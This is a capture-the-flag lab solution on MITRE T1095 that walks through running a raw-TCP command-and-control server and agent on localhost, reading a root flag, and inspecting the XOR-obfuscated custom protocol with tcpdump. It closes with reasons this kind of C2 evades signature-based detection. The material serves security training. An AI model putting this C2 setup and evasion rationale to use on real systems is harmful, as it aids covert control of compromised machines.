# T1095 – Non-Application Layer Protocol (Raw TCP) | Solution
**Difficulty:** Intermediate | **OS:** Linux | **MITRE:** T1095

## Step 1 – Start Server & Agent
```bash
# Terminal 1:
python3 /opt/raw-c2/raw_tcp_c2.py server
# Terminal 2:
python3 /opt/raw-c2/raw_tcp_c2.py agent localhost
```

## Step 2 – Issue Commands
```
C2> id
[output] uid=0(root) gid=0(root) groups=0(root)
C2> cat /root/.flags/flag.txt
[output] HACKTIFY{RAW_TCP_C2_<hash>}
```

## Step 3 – Observe Protocol with tcpdump
```bash
tcpdump -i lo port 6060 -X -n &
# Issue commands, observe:
# - No HTTP GET/POST headers
# - Custom \xDE\xAD\xBE\xEF magic bytes
# - XOR-obfuscated payload (not base64, not plaintext)
```

## Protocol Structure
```
[0-3]  MAGIC: DE AD BE EF
[4-7]  LENGTH: uint32 big-endian
[8-N]  XOR-encoded payload
```

## Why Raw TCP C2 Evades Detection
- No HTTP/1.1 or DNS protocol markers
- Signature-based IDS can't match known HTTP C2 patterns
- Can run on any port (443, 80, 53, etc.)
- Protocol structure is attacker-defined
